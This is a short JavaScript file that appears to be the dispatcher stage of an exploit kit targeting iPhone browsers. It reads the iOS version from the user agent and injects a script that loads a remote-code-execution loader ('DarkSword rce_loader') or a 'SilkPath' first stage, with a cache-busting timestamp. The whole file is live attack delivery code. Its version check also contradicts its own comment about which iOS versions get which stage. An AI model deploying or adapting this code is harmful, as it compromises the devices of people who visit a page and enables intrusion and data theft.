(function () {
  var ua = navigator.userAgent || "";
  function pad(s) { s = String(s || "0"); return s.length === 1 ? "0" + s : s; }
  function getIOSVersion() {
    var u = ua.match(/iPhone OS (\d+)_(\d+)(?:_(\d+))?/);
    if (!u) u = ua.match(/CPU OS (\d+)_(\d+)(?:_(\d+))?/);
    if (!u) u = ua.match(/iOS\/(\d+)\.(\d+)(?:\.(\d+))?/);
    if (!u) u = ua.match(/Version\/(\d+)\.(\d+)(?:\.(\d+))?/);
    if (!u) return 0;
    return parseInt(pad(u[1]) + pad(u[2]) + (u[3] ? pad(u[3]) : "00"), 10);
  }
  var ver = getIOSVersion();
  function loadScript(src) {
    var s = document.createElement("script");
    s.src = src + (src.indexOf("?") >= 0 ? "&" : "?") + Date.now();
    document.head.appendChild(s);
  }
  // 18.4+ and iOS 26.x → DarkSword rce_loader (picks 18.4/18.5/18.6/18.7/26 workers)
  // 18.0–18.3 → SilkPath stage1
  if (ver >= 180300 || ver >= 190000) {
    loadScript("rce_loader.js");
  } else {
    loadScript("34ef644ff217a50beadde64dc8e23a7dx.js");
  }
})();
